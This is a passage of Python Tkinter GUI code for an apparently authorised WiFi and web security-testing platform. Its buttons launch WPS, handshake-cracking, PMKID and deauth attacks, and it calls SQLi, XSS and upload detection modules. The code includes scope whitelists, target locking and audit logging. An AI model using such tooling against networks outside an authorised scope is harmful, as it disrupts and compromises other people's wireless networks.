        tk.Label(left, text="AP 列表（点选）", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        # Dashboard has its own AP listbox; it mirrors the WiFi view's
        # listbox (two widgets, synced selection — Tk cannot safely
        # reparent one widget between two views).
        self.dash_ap_list = tk.Listbox(left, bg=CARD, fg=FG, width=34,
                                       font=("Monospace", 10),
                                       highlightbackground=BORDER,
                                       selectbackground=BLUE_DARK,
                                       exportselection=False)
        self.dash_ap_list.pack(fill="both", expand=True, padx=6, pady=2)
        self.dash_ap_list.bind("<<ListboxSelect>>", self._on_dash_ap_select)
        self.dash_ap_list.bind("<Control-c>", self._copy_selected_ap)
        self.dash_ap_list.bind("<Button-3>", self._copy_selected_ap)
        tk.Label(left, text="范围白名单", bg=CARD, fg=MUTED,
                 font=("Monospace", 10, "bold")).pack(anchor="w", padx=6, pady=(6, 0))
        scope_txt = "\n".join(
            f"  {e.ssid}  {e.bssid}" for e in self.scope.entries) or "  （未加载）"
        tk.Label(left, text=scope_txt, bg=CARD, fg=GREEN,
                 font=("Monospace", 9), justify="left").pack(anchor="w", padx=6, pady=2)

        # Middle: status-distribution bars + recent tasks table.
        middle = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                          highlightthickness=1)
        middle.pack(side="left", fill="both", expand=True, padx=4)
        tk.Label(middle, text="任务状态分布", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        self.dist_canvas = tk.Canvas(middle, bg=CARD, height=96,
                                     highlightthickness=0)
        self.dist_canvas.pack(fill="x", padx=6)
        tk.Label(middle, text="最近任务", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=(6, 0))
        recent_cols = ("ID", "SSID", "状态", "方法", "进度")
        self.recent_tree = ttk.Treeview(middle, columns=recent_cols,
                                        show="headings", height=6)
        for col, w in zip(recent_cols, (50, 140, 70, 110, 60)):
            self.recent_tree.heading(col, text=col)
            self.recent_tree.column(col, width=w, anchor="w", stretch=True)
        self.recent_tree.pack(fill="both", expand=True, padx=6, pady=4)

        # Right: today's tasks + AI panel + blue primary button.
        right = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                         highlightthickness=1)
        right.pack(side="left", fill="both", expand=False, padx=(4, 0))
        tk.Label(right, text="今日任务", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        self.today_list = tk.Listbox(right, bg=CARD, fg=FG, width=34,
                                     font=("Monospace", 10),
                                     highlightbackground=BORDER,
                                     selectbackground=BLUE_DARK,
                                     exportselection=False)
        self.today_list.pack(fill="both", expand=True, padx=6, pady=2)
        tk.Label(right, text="AI 诊断（一句）", bg=CARD, fg=MUTED,
                 font=("Monospace", 10)).pack(anchor="w", padx=6, pady=(6, 0))
        self.ai_lbl = tk.Label(right, text="AI 未诊断", bg=CARD, fg=FG,
                               font=("Monospace", 10), wraplength=280,
                               justify="left")
        self.ai_lbl.pack(anchor="w", padx=6)
        tk.Button(right, text="AI 分析", bg=CARD, fg=FG,
                  command=self.on_ai_diagnose).pack(anchor="w", padx=6, pady=2)
        tk.Button(right, text="进入 WiFi 安全实验 →", bg=BLUE, fg="white",
                  font=("Monospace", 11, "bold"), activebackground=BLUE_DARK,
                  command=lambda: self._show_tab("WiFi安全实验")).pack(
                      fill="x", padx=6, pady=8)

    def _refresh_distribution(self) -> None:
        """Horizontal status bars (middle column): cracked green,
        attacking blue, failed red, other grey."""
        c = self.dist_canvas
        if c is None:
            return
        c.delete("all")
        stats = self.store.stats()
        rows = (("已破解", stats["cracked"], GREEN),
                ("攻击中", stats["attacking"], BLUE),
                ("失败", stats["failed"], RED),
                ("待扫描/已发现", stats["found"], MUTED))
        total = max(1, sum(v for _n, v, _c in rows))
        y = 6
        for name, count, color in rows:
            c.create_text(4, y + 8, anchor="w", text=f"{name} {count}",
                          fill=FG, font=("Monospace", 10))
            w = max(4, int(220 * count / total))
            c.create_rectangle(130, y, 130 + w, y + 14, fill=color, outline="")
            y += 22

    def _refresh_recent_and_today(self) -> None:
        tasks = self.store.list_tasks()[:6]
        for row in self.recent_tree.get_children():
            self.recent_tree.delete(row)
        for t in tasks:
            self.recent_tree.insert("", "end", values=(
                t["id"], t["ssid"], t["state"], t["method"],
                f"{t.get('progress') or 0:.0f}%"))
        self.today_list.delete(0, "end")
        for t in tasks:
            self.today_list.insert("end",
                                   f"#{t['id']} {t['ssid']} {t['state']} {t['method']}")
        if not tasks:
            self.today_list.insert("end", "（今日暂无任务）")

    # -- WiFi view: AP + device list, attack buttons, NIC, charts ----------
    def _build_wifi_view(self, parent: tk.Frame) -> None:
        wifi = tk.Frame(parent, bg=BG)
        wifi.pack(fill="both", expand=True)
        left = tk.Frame(wifi, bg=BG)
        left.pack(side="left", fill="both", expand=False)
        self._wifi_left = left
        # v0.4.18: 只显示 WiFi 开关 — 隐藏设备列表，只看 AP；扫描仍在
        # 后台收集设备（deauth 要用），只是不显示。
        self._wifi_only_var = tk.BooleanVar(value=False)
        tk.Checkbutton(left, text="只显示 WiFi（隐藏设备）",
                       variable=self._wifi_only_var,
                       bg=BG, fg=FG, selectcolor=CARD, activebackground=BG,
                       command=self._toggle_wifi_only).pack(anchor="w")
        tk.Label(left, text="AP 列表（点选）", bg=BG, fg=FG,
                 font=("Monospace", 10, "bold")).pack(anchor="w")
        self.ap_list = tk.Listbox(left, bg=CARD, fg=FG, width=34,
                                  font=("Monospace", 10),
                                  highlightbackground=BORDER,
                                  selectbackground=BLUE_DARK,
                                  exportselection=False)
        self.ap_list.pack(fill="both", expand=True)
        self.ap_list.bind("<<ListboxSelect>>", self._on_ap_select)
        self.ap_list.bind("<Control-c>", self._copy_selected_ap)
        self.ap_list.bind("<Button-3>", self._copy_selected_ap)
        right = tk.Frame(wifi, bg=BG)
        right.pack(side="left", fill="both", expand=True, padx=(6, 0))
        self._wifi_right = right
        tk.Label(right, text="连接设备列表（默认可见，无需再点）",
                 bg=BG, fg=FG, font=("Monospace", 10, "bold")).pack(anchor="w")
        dev_frame = tk.Frame(right, bg=BG)
        dev_frame.pack(fill="both", expand=True)
        self.dev_tree = ttk.Treeview(dev_frame, columns=DEVICE_COLUMNS,
                                     show="headings", height=8)
        for col in DEVICE_COLUMNS:
            self.dev_tree.heading(col, text=col,
                                  command=lambda c=col: self._on_dev_sort(c))
            # stretch=False + minwidth=width: Tk must not squeeze the
            # date columns when the table is wider than the window —
            # the horizontal scrollbar handles the overflow instead.
            self.dev_tree.column(col, width=DEVICE_WIDTHS.get(col, 90),
                                 anchor="w", stretch=False,
                                 minwidth=DEVICE_WIDTHS.get(col, 90))
        vsb = ttk.Scrollbar(dev_frame, orient="vertical", command=self.dev_tree.yview)
        hsb = ttk.Scrollbar(dev_frame, orient="horizontal", command=self.dev_tree.xview)
        self.dev_tree.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        self.dev_tree.grid(row=0, column=0, sticky="nsew")
        vsb.grid(row=0, column=1, sticky="ns")
        hsb.grid(row=1, column=0, sticky="ew")
        dev_frame.grid_rowconfigure(0, weight=1)
        dev_frame.grid_columnconfigure(0, weight=1)
        self.dev_tree.bind("<<TreeviewSelect>>", self._on_dev_select)

        # Attack buttons: selected AP + human confirm before queueing.
        atk = tk.Frame(parent, bg=BG)
        atk.pack(fill="x", pady=2)
        tk.Button(atk, text="开始 自动链", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("auto")).pack(side="left", padx=2)
        tk.Button(atk, text="开始 WPS", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("wps")).pack(side="left", padx=2)
        tk.Button(atk, text="开始 WPS -p", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("wps-pin")).pack(side="left", padx=2)
        tk.Button(atk, text="开始 握手+hashcat", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("handshake")).pack(side="left", padx=2)
        pmkid_ok, _ = pmkid_tools_present()
        tk.Button(atk, text="开始 PMKID", bg=CARD, fg=FG,
                  state="normal" if pmkid_ok else "disabled",
                  command=lambda: self._start_attack("pmkid")).pack(side="left", padx=2)
        tk.Button(atk, text="对选中设备 deauth", bg=CARD, fg=FG,
                  command=self._deauth_selected_station).pack(side="left", padx=2)
        tk.Button(atk, text="全部设备 deauth（广播）", bg=CARD, fg=FG,
                  command=self._deauth_broadcast).pack(side="left", padx=2)
        tk.Label(atk, text="deauth 后端", bg=BG, fg=MUTED).pack(
            side="left", padx=(4, 0))
        # ttk.Combobox（不用 tk.OptionMenu）：OptionMenu 是经典 tk
        # Menubutton，默认浅色，在深色界面上看着像反灰，嵌入职业
        # 平台时用户报点按无反应（2026-12-02）。Combobox 与职业
        # 平台 AI 自主面板同款，readonly 可点，值仍进同一个变量。
        ttk.Combobox(atk, textvariable=self._deauth_backend_var,
                     values=["aireplay-ng", "mdk4", "auto"],
                     width=12, state="readonly").pack(side="left")
        tk.Button(atk, text="开始实时扫描", bg=CARD, fg=FG,
                  command=self._start_live_scan).pack(side="left", padx=2)
        tk.Button(atk, text="重建监听口", bg=CARD, fg=FG,
                  command=self._rebuild_monitor).pack(side="left", padx=2)
        tk.Button(atk, text="停止实时扫描", bg=CARD, fg=FG,
                  command=self._stop_live_scan).pack(side="left", padx=2)
        tk.Button(atk, text="导出报告/证据包", bg=CARD, fg=FG,
                  command=self._export_report).pack(side="left", padx=2)
        tk.Button(atk, text="历史归档", bg=CARD, fg=FG,
                  command=self._show_history).pack(side="left", padx=2)

        # NIC panel (v0.4.11): rows built from detected interfaces,
        # not the hardcoded four names — on another machine the card
        # names differ. Each row shows name/mode/channel/state plus
        # driver/chipset/role/monitor/injection. eth0 is visibly grey:
        # grey background + grey text, disabled — it must look unusable.
        nic_frame = tk.Frame(parent, bg=BG, highlightbackground=BORDER,
                             highlightthickness=1)
        nic_frame.pack(fill="x", pady=4)
        tk.Label(nic_frame, text="网卡", bg=BG, fg=FG,
                 font=("Monospace", 10, "bold")).pack(side="left", padx=4)
        self._nic_frame = nic_frame
        self._nic_rows: dict[str, tk.Frame] = {}
        self._nic_detail_labels: dict[str, tk.Label] = {}
        self._build_nic_rows()
        self._refresh_nic()

        self.chart = tk.Canvas(parent, bg=CARD, height=70,
                               highlightbackground=BORDER,
                               highlightthickness=1)
        self.chart.pack(fill="x", pady=4)
        self._draw_charts()

    # -- vulnerability-management view: full task table ----------------------
    def _build_vuln_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="任务（双击看详情）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w")
        tk.Label(parent, text="失败原因会映射到下一步（无握手 / WPS 锁定 / 信号弱 / 词表穷举），见任务详情。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        task_frame = tk.Frame(parent, bg=BG)
        task_frame.pack(fill="both", expand=True, pady=4)
        self.task_tree = ttk.Treeview(task_frame, columns=TASK_COLUMNS,
                                      show="headings", height=10)
        for col in TASK_COLUMNS:
            self.task_tree.heading(col, text=col)
            self.task_tree.column(col, width=TASK_WIDTHS.get(col, 110),
                                  anchor="w", stretch=True)
        tsb = ttk.Scrollbar(task_frame, orient="horizontal", command=self.task_tree.xview)
        self.task_tree.configure(xscrollcommand=tsb.set)
        self.task_tree.pack(side="top", fill="both", expand=True)
        tsb.pack(side="top", fill="x")
        self.task_tree.bind("<Double-1>", self._on_task_double_click)
        self._refresh_tasks()

    # -- verification queue view (v0.4, P0-4) -------------------------------
    def _build_queue_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="验证队列（失败结果先到这里，验过才进报告）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w")
        tk.Label(parent, text="未验证的结果不进报告汇总表和逐条发现；高严重度判误报 / 无法复现需要第二人复核（复核人 + 理由）。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        queue_cols = ("编号", "任务", "标题", "声称严重度", "状态", "建议结论", "验证人")
        qframe = tk.Frame(parent, bg=BG)
        qframe.pack(fill="both", expand=True, pady=4)
        self.queue_tree = ttk.Treeview(qframe, columns=queue_cols,
                                       show="headings", height=10)
        for col, w in zip(queue_cols, (70, 60, 300, 90, 100, 110, 90)):
            self.queue_tree.heading(col, text=col)
            self.queue_tree.column(col, width=w, anchor="w", stretch=True)
        self.queue_tree.pack(side="top", fill="both", expand=True)
        self.queue_tree.bind("<Double-1>", lambda _e: self._verify_selected_queue())
        qbtns = tk.Frame(parent, bg=BG)
        qbtns.pack(fill="x", pady=2)
        tk.Button(qbtns, text="验证选中条目…", bg=BLUE, fg="white",
                  command=self._verify_selected_queue).pack(side="left", padx=2)
        tk.Button(qbtns, text="重新打开选中条目", bg=CARD, fg=FG,
                  command=self._reopen_selected_queue).pack(side="left", padx=2)
        self._refresh_queue()

    def _refresh_queue(self) -> None:
        if not hasattr(self, "queue_tree"):
            return
        for row in self.queue_tree.get_children():
            self.queue_tree.delete(row)
        for q in self.store.list_queue():
            self.queue_tree.insert("", "end", values=(
                q["queue_no"], q["task_id"], q["title"],
                q["claimed_severity"], q["status"],
                q.get("suggested_outcome", "") or "—",
                q.get("verifier", "") or "—"))

    def _selected_queue_id(self) -> int | None:
        sel = self.queue_tree.selection()
        if not sel:
            return None
        vals = self.queue_tree.item(sel[0], "values")
        if not vals:
            return None
        for q in self.store.list_queue():
            if q["queue_no"] == vals[0]:
                return q["id"]
        return None

    def _verify_selected_queue(self) -> None:
        qid = self._selected_queue_id()
        if qid is None:
            self._alert("未选条目", "请先在验证队列里点选一条。")
            return
        item = self.store.get_queue_item(qid)
        if item is None:
            return
        win = tk.Toplevel(self.root)
        win.title(f"验证 {item['queue_no']}")
        win.configure(bg=BG)
        tk.Label(win, text=f"{item['queue_no']} {item['title']}\n"
                           f"声称严重度：{item['claimed_severity']}　建议结论："
                           f"{item.get('suggested_outcome', '') or '—'}",
                 bg=BG, fg=FG, font=("Monospace", 10), justify="left").pack(
                     anchor="w", padx=12, pady=6)
        tk.Label(win, text="验证结论：", bg=BG, fg=FG).pack(anchor="w", padx=12)
        outcome_var = tk.StringVar(win, value="已确认")
        tk.OptionMenu(win, outcome_var, "已确认", "误报", "无法复现",
                      "需客户确认").pack(anchor="w", padx=12)
        entries: dict[str, tk.Entry] = {}
        for label, key in (("验证人：", "verifier"), ("理由 / 证据：", "reason"),
                          ("复核人（高严重度判误报/无法复现必填）：", "reviewer"),
                          ("复核理由：", "review_note"),
                          ("CVSS 向量（人工注明，未评可留空）：", "cvss"),
                          ("CWE（待填可留空）：", "cwe")):
            tk.Label(win, text=label, bg=BG, fg=FG).pack(anchor="w", padx=12)
            ent = tk.Entry(win, bg=CARD, fg=FG, width=60)
            ent.pack(fill="x", padx=12)
            entries[key] = ent

        def _submit():
            try:
                updated = self.store.verify_queue_item(
                    qid, outcome_var.get(),
                    verifier=entries["verifier"].get(),
                    reason=entries["reason"].get(),
                    reviewer=entries["reviewer"].get(),
                    review_note=entries["review_note"].get(),
                    cvss=entries["cvss"].get(), cwe=entries["cwe"].get())
            except ValueError as exc:
                self._alert("验证被拒", str(exc))
                return
            if not self._audit_event(
                    "批准", action=f"队列验证 {item['queue_no']} → {updated['status']}",
                    target=item["asset"], detail_ref=entries["reason"].get()[:120],
                    result=updated["status"]):
                self._audit_fail_closed("队列验证审计写入")
            self.log(f"队列 {item['queue_no']} 已验证：{updated['status']}（验证人 {updated['verifier']}）")
            self._refresh_queue()
            win.destroy()

        tk.Button(win, text="提交验证结论", bg=BLUE, fg="white",
                  command=_submit).pack(padx=12, pady=8, anchor="w")
        tk.Button(win, text="取消", bg=CARD, fg=FG,
                  command=win.destroy).pack(padx=12, pady=4, anchor="w")

    def _reopen_selected_queue(self) -> None:
        qid = self._selected_queue_id()
        if qid is None:
            self._alert("未选条目", "请先在验证队列里点选一条。")
            return
        reason = self._ask_text("重新打开", "重开原因（出现新证据 / 版本变化）：")
        if reason is None:
            return
        try:
            item = self.store.reopen_queue_item(qid, reason or "")
        except ValueError as exc:
            self._alert("重开被拒", str(exc))
            return
        self.log(f"队列 {item['queue_no']} 已重新打开：{reason or '出现新证据'}")
        self._refresh_queue()

    # -- defense view: RESERVED placeholder only (v0.4) ----------------------
    def _build_defense_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="防守", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Label(parent, text="本机防御自检（只读，不改系统）：SSH、对外监听、"
                              "防火墙、Kill Switch、审计。结果写审计日志。",
                 bg=BG, fg=MUTED, font=("Monospace", 10)).pack(anchor="w")
        tk.Button(parent, text="运行防御自检", bg=CARD, fg=FG,
                  command=self._refresh_defense).pack(anchor="w", pady=4)
        self._defense_lbl = tk.Label(parent, text="尚未运行自检", bg=BG,
                                     fg=FG, font=("Monospace", 10),
                                     justify="left", anchor="w")
        self._defense_lbl.pack(anchor="w", pady=4)
        for name, note in (
                ("监控（预留）", "监控 → 发现：扫描 / 弱口令尝试告警，留位。"),
                ("告警（预留）", "告警分流：误报不直接触发处置，留位。"),
                ("自动拦截（预留，未建）", "只有可逆防御白名单里的动作才允许自动，名单未建，不自动。"),
                ("锁定 / 追踪（预留，未建）", "锁源 IP / 锁账号 / 锁本机 + 追踪时间线，留位。")):
            card = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                            highlightthickness=1)
            card.pack(fill="x", pady=4)
            tk.Label(card, text=f"{name}  ——  预留", bg=CARD, fg=FG,
                     font=("Monospace", 11, "bold")).pack(side="left", padx=8, pady=6)
            tk.Label(card, text=note, bg=CARD, fg=MUTED,
                     font=("Monospace", 10)).pack(side="left", padx=8)

    # -- report view: export + pre-flight summary ----------------------------
    def _build_report_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="实验报告", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Button(parent, text="导出报告 / 证据包", bg=BLUE, fg="white",
                  font=("Monospace", 11, "bold"), activebackground=BLUE_DARK,
                  command=self._export_report).pack(anchor="w", pady=4)
        tk.Button(parent, text="历史归档", bg=CARD, fg=FG,
                  command=self._show_history).pack(anchor="w", pady=2)
        self.report_lbl = tk.Label(parent, text="", bg=BG, fg=FG,
                                   font=("Monospace", 10), justify="left",
                                   anchor="w")
        self.report_lbl.pack(anchor="w", pady=6)
        self._refresh_report_view()

    def _refresh_report_view(self) -> None:
        stats = self.store.stats()
        items = self._preflight_items()
        pre = "\n".join(
            f"  {'演示' if g is None else ('✓' if g else '✗')} {n}（{d}）"
            for n, g, d in items)
        self.report_lbl.config(
            text=f"任务统计：总数 {stats['total']}，已发现 {stats['found']}，"
                 f"攻击中 {stats['attacking']}，已破解 {stats['cracked']}，"
                 f"失败 {stats['failed']}，成功率 {stats['success_rate']:.0f}%\n"
                 f"验证队列：{self.store.queue_stats()}\n"
                 f"自检：\n{pre}\n\n报告按十节模板排版（封面 / 摘要 / 范围与授权 / 方法论与局限 / "
                 "发现汇总 / 逐条发现 / 攻击链 / 修复路线图 / 复测 / 附录），见导出文件 report.html。"
                 "未验证的发现不进报告正文，只进待验证清单。")

    # -- Web view: wired to the three top-level Web modules --------------
    # web-wiring-v1
    # SQL注入 / XSS / 文件上传，接线在 2026-12-05：只改 Web 页，
    # 不动 WiFi 结构。三个模块在职业平台顶层（web_sqli.py /
    # web_xss.py / web_upload.py），各返回 {vulnerable, evidence,
    # method, reason}，各有 lock_target(url, param) 不可变快照。
    # 本文件不读、不复制、不运行这三个模块的源码，只按接口调用；
    # 导入失败时显示“模块未安装”，不让 GUI 崩掉。
    WEB_MODULES = (
        # (显示名, 模块名, 类名, 检测方法名, 默认参数名, 说明)
        ("SQL注入", "web_sqli", "WebSqli", "sqli_scan", "id",
         "报错型 + 布尔型检测，不取数据、不写、不删"),
        ("XSS", "web_xss", "WebXss", "xss_scan", "q",
         "反射型检测，无害标记，不 POST、不测存储型"),
        ("文件上传", "web_upload", "WebUpload", "file_upload_scan", "file",
         "只传一次无害 .txt，不传可执行文件、不执行上传文件"),
    )

    def _build_web_view(self, parent: tk.Frame) -> None:
        tk.Label(parent, text="Web 安全检测（只打约定目标）", bg=BG, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", pady=4)
        tk.Label(parent, text="先锁定目标，再点检测；只做检测，不取数据、"
                              "不写、不删、不执行上传文件。未锁定不检测，"
                              "急停锁定 / 授权失效时检测被拒。",
                 bg=BG, fg=MUTED, font=("Monospace", 10),
                 wraplength=900, justify="left").pack(anchor="w")
        self._web_state: dict[str, dict] = {}
        for name, mod_name, cls_name, scan_name, default_param, desc in \
                self.WEB_MODULES:
            card = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                            highlightthickness=1)
            card.pack(fill="x", pady=4)
            tk.Label(card, text=name, bg=CARD, fg=FG,
                     font=("Monospace", 11, "bold")).pack(anchor="w",
                                                          padx=8, pady=(6, 0))
            tk.Label(card, text=desc, bg=CARD, fg=MUTED,
                     font=("Monospace", 10)).pack(anchor="w", padx=8)
            row = tk.Frame(card, bg=CARD)
            row.pack(fill="x", padx=8, pady=4)
            tk.Label(row, text="目标 URL", bg=CARD, fg=FG,
                     font=("Monospace", 10)).pack(side="left")
            url_ent = tk.Entry(row, width=62, bg=BG, fg=FG,
                               insertbackground=FG,
                               font=("Monospace", 10))
            url_ent.pack(side="left", padx=(4, 12))
            tk.Label(row, text="参数", bg=CARD, fg=FG,
                     font=("Monospace", 10)).pack(side="left")
            param_ent = tk.Entry(row, width=14, bg=BG, fg=FG,
                                 insertbackground=FG,
                                 font=("Monospace", 10))
            param_ent.insert(0, default_param)
            param_ent.pack(side="left", padx=(4, 12))
            tk.Button(row, text="锁定", bg=CARD, fg=FG,
                      command=lambda n=name: self._on_web_lock(n)
                      ).pack(side="left", padx=4)
            tk.Button(row, text="检测", bg=CARD, fg=FG,
                      command=lambda n=name: self._on_web_scan(n)
                      ).pack(side="left", padx=4)
            result_lbl = tk.Label(card, text="未锁定", bg=CARD, fg=MUTED,
                                  font=("Monospace", 10), anchor="w",
                                  justify="left", wraplength=900)
            result_lbl.pack(fill="x", padx=8, pady=(0, 6))
            self._web_state[name] = {
                "module": mod_name, "class": cls_name, "scan": scan_name,
                "url_entry": url_ent, "param_entry": param_ent,
                "result_label": result_lbl, "locked": False,
                "locked_url": "", "locked_param": "", "instance": None,
                "busy": False,
            }

    def _web_load_module(self, mod_name: str, cls_name: str):
        """Lazy import one Web module; returns (class, error).

        Tries the normal import first, then the platform top level
        (职业平台根目录，web_*.py 在那里) — searched, not assumed.
        Never crashes the caller; failure is reported as a string.
        """
        import importlib
        import sys
        try:
            mod = importlib.import_module(mod_name)
            return getattr(mod, cls_name), ""
        except (ImportError, AttributeError):
            pass
        candidates = [
            os.path.join(self._base_dir, "..", mod_name + ".py"),
            os.path.join(self._base_dir, mod_name + ".py"),
            os.path.join("/media/data/aitools", mod_name + ".py"),
        ]
        for path in candidates:
            try:
                if os.path.isfile(path):
                    sys_dir = os.path.dirname(os.path.abspath(path))
                    if sys_dir not in sys.path:
                        sys.path.insert(0, sys_dir)
                    mod = importlib.import_module(mod_name)
                    return getattr(mod, cls_name), ""
            except (ImportError, AttributeError):
                continue
        return None, "模块未安装"

    def _web_set_result(self, name: str, text: str, colour: str = MUTED) -> None:
        state = self._web_state.get(name)
        if state is not None:
            try:
                state["result_label"].config(text=text, fg=colour)
            except tk.TclError:
                pass

    def _on_web_lock(self, name: str) -> None:
        state = self._web_state.get(name)
        if state is None:
            return
        url = state["url_entry"].get().strip()
        param = state["param_entry"].get().strip()
        if not url or not param:
            self._web_set_result(name, "被拒：先填目标 URL 和参数。", RED)
            return
        allowed, reason = self._gate_active_action(f"Web {name} 锁定")
        if not allowed:
            self._web_set_result(name, f"被拒：{reason}", RED)
            self.log(f"Web {name} 锁定被拒。")
            return
        cls, err = self._web_load_module(state["module"], state["class"])
        if cls is None:
            self._web_set_result(name, f"被拒：{err}。", RED)
            self.log(f"Web {name} 锁定被拒：模块未安装。")
            return
        try:
            try:
                inst = cls()
            except TypeError:
                inst = cls(self._base_dir)
        except Exception as exc:
            self._web_set_result(name, f"被拒：模块无法初始化：{exc}", RED)
            return
        try:
            result = inst.lock_target(url, param)
        except Exception as exc:
            self._web_set_result(name, f"被拒：{exc}", RED)
            self.log(f"Web {name} 锁定被拒。")
            return
        if result is False or (isinstance(result, dict)
                               and not result.get("ok", True)):
            detail = ""
            if isinstance(result, dict):
                detail = str(result.get("reason", ""))[:120]
            self._web_set_result(name, f"被拒：{detail or '锁定失败'}", RED)
            self.log(f"Web {name} 锁定被拒。")
            return
        state["instance"] = inst
        state["locked"] = True
        state["locked_url"] = url
        state["locked_param"] = param
        self._web_set_result(name, f"已锁定：{name}，目标与参数已记入快照。",
                             GREEN)
        self.log(f"Web {name} 已锁定。")

    def _on_web_scan(self, name: str) -> None:
        state = self._web_state.get(name)
        if state is None:
            return
        if state["busy"]:
            return
        url = state["url_entry"].get().strip()
        param = state["param_entry"].get().strip()
        if not state["locked"] or state["instance"] is None:
            self._web_set_result(name, "被拒：先点锁定，再点检测。", RED)
            return
        if url != state["locked_url"] or param != state["locked_param"]:
            self._web_set_result(
                name, "被拒：目标或参数改了，先重新锁定该目标。", RED)
            return
        allowed, reason = self._gate_active_action(f"Web {name} 检测")
        if not allowed:
            self._web_set_result(name, f"被拒：{reason}", RED)
            self.log(f"Web {name} 检测被拒。")
            return
        state["busy"] = True
        self._web_set_result(name, "检测中…", MUTED)
        inst = state["instance"]
        scan_name = state["scan"]

        def _run() -> None:
            try:
                result = getattr(inst, scan_name)(url, param)
            except Exception as exc:
                result = {"vulnerable": False, "error": True,
                          "evidence": "", "method": scan_name,
                          "reason": f"检测异常：{exc}"}
            # Thread-safe: never touch Tk from the worker thread.
            # The main thread drains _ui_queue in _tick (every 500 ms),
            # same pattern as scan / task_done.
            self._ui_queue.put(("web_result", (name, result)))

        threading.Thread(target=_run, daemon=True).start()

    def _web_show_result(self, name: str, result) -> None:
        state = self._web_state.get(name)
        if state is None:
            return
        state["busy"] = False
        if not isinstance(result, dict):
            self._web_set_result(name, "被拒：模块返回异常。", RED)
            return
        evidence = str(result.get("evidence", ""))[:120]
        reason = str(result.get("reason", ""))[:120]
        method = str(result.get("method", ""))[:40]
        if result.get("error"):
            self._web_set_result(
                name, f"检测失败：{name} —— {reason}", RED)
            self.log(f"Web {name} 检测异常：{reason}")
        elif result.get("vulnerable"):
            text = f"发现可利用：{name}（方法 {method}）"
            if reason:
                text += f"\n{reason}"
            if evidence:
                text += f"\n证据：{evidence}"
            self._web_set_result(name, text, RED)
            self.log(f"Web {name} 检测：发现可利用（{method}）。")
        else:
            text = f"未发现：{name}"
            if reason:
                text += f" —— {reason}"
            self._web_set_result(name, text, GREEN)
            self.log(f"Web {name} 检测：未发现。")

    def _on_web_reserved(self, name: str) -> None:
        # Retired with web-wiring-v1: the Web tab is wired now.
        self.log(f"Web {name}：已接线，请用锁定 / 检测。")

    def _on_dash_ap_select(self, _event=None) -> None:
        """Dashboard AP listbox: mirror the selection into the WiFi
        view's listbox, then show that AP's devices.

        Guarded by _syncing_ap_selection: programmatic selection_set
        fires <<ListboxSelect>> too, so without the guard the two
        listboxes ping-pong each other forever (v0.4 freeze on Kali
        when the user clicked asus3000 in the AP list).
        """
        if getattr(self, "_syncing_ap_selection", False):
            return
        sel = self.dash_ap_list.curselection()
        if not sel:
            return
        self._syncing_ap_selection = True
        try:
            self.ap_list.selection_clear(0, "end")
            self.ap_list.selection_set(sel[0])
        finally:
            self._syncing_ap_selection = False
        ap = self._selected_ap()
        if ap:
            self._show_devices(ap["bssid"])

    # -- data ---------------------------------------------------------------
    def _load_demo_or_empty(self) -> None:
        if self.demo:
            self.aps, self.stations = parse_airodump_csv(DEMO_CSV)
            self._refresh_ap_list()
            if self.aps:
                self.ap_list.selection_set(0)
                self.dash_ap_list.selection_set(0)
            self._show_devices(self.aps[0]["bssid"] if self.aps else "")
            self._draw_charts()

    def _toggle_wifi_only(self) -> None:
        """只显示 WiFi 开关（v0.4.18）：隐藏/恢复设备列表。

        只改显示，不改扫描：扫描仍在后台收集设备（deauth 要用），
        隐藏时设备树照常更新，只是看不见。勾上时 AP 列表展开占满。
        """
        if self._wifi_only_var.get():
            self._wifi_right.pack_forget()
            self._wifi_left.pack_configure(expand=True)
        else:
            self._wifi_left.pack_configure(expand=False)
            self._wifi_right.pack(side="left", fill="both",
                                  expand=True, padx=(6, 0))

    def _refresh_ap_list(self) -> None:
        # ap-list-stable-v1 (Kali 2026-12-12): the scan refresh used
        # to delete(0, "end") and re-insert every AP sorted by
        # signal, so rows jumped on every update — the user could
        # not copy the list or click a row steadily. Keep the
        # display order stable (existing APs keep their row, new
        # APs append at the end, gone APs drop out) and update row
        # text in place only when it changed. Short display form so
        # the list fits in 34 chars; the full BSSID stays in
        # self._ap_display_order for selection mapping and copy.
        sel = self._selected_ap()
        sel_bssid = sel["bssid"] if sel else None
        fresh = {ap["bssid"]: ap for ap in self.aps}
        old_order = getattr(self, "_ap_display_order", None) or []
        order = [fresh[ap["bssid"]] for ap in old_order
                 if ap["bssid"] in fresh]
        known = {ap["bssid"] for ap in order}
        order += [ap for ap in sort_aps(self.aps, "signal")
                  if ap["bssid"] not in known]
        self._ap_display_order = order
        texts = [f"{ap['ssid']} …{ap['bssid'][-8:]} "
                 f"CH{ap['channel']} {ap['power']}dBm" for ap in order]
        for box in (self.ap_list, self.dash_ap_list):
            self._sync_listbox(box, texts)
        if sel_bssid:
            for idx, ap in enumerate(order):
                if ap["bssid"] == sel_bssid:
                    self._syncing_ap_selection = True
